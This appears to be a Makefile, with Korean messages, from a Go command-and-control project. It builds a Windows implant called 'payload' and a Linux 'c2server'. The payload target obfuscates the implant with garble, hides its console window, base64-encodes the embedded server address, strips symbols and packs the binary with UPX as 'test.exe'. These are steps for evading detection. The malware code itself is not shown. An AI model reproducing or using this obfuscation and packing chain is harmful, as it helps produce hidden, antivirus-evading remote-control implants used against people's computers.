SERVER ?= 192.168.204.128
GARBLE ?= garble
GARBLE_FLAGS ?= -literals -tiny
UPX ?= upx

.PHONY: all payload server test clean

all: payload server

test:
	go vet ./protocol ./server
	go test ./protocol ./server
	GOOS=windows GOARCH=amd64 go vet ./payload

payload:
	@command -v $(GARBLE) >/dev/null || { \
		echo "garble을 찾을 수 없습니다. 설치 후 PATH에 추가하세요:"; \
		echo "  go install mvdan.cc/garble@v0.17.0"; \
		echo "  export PATH=\$$PATH:\$$(go env GOPATH)/bin"; \
		echo "난독화 없이 빌드하려면: make GARBLE=go GARBLE_FLAGS= payload"; \
		exit 1; }
	@command -v $(UPX) >/dev/null || { echo "upx를 찾을 수 없습니다. 압축 없이 빌드하려면: make payload UPX="; exit 1; }
	mkdir -p dist
	GOOS=windows GOARCH=amd64 $(GARBLE) $(GARBLE_FLAGS) build -trimpath -ldflags "-s -w -H windowsgui -X main.defaultServer=$$(printf %s '$(SERVER)' | base64 -w0)" -o dist/test.exe ./payload
	$(UPX) --best --lzma dist/test.exe

server:
	mkdir -p dist
	GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-s -w" -o dist/c2server ./server

clean:
	rm -rf dist
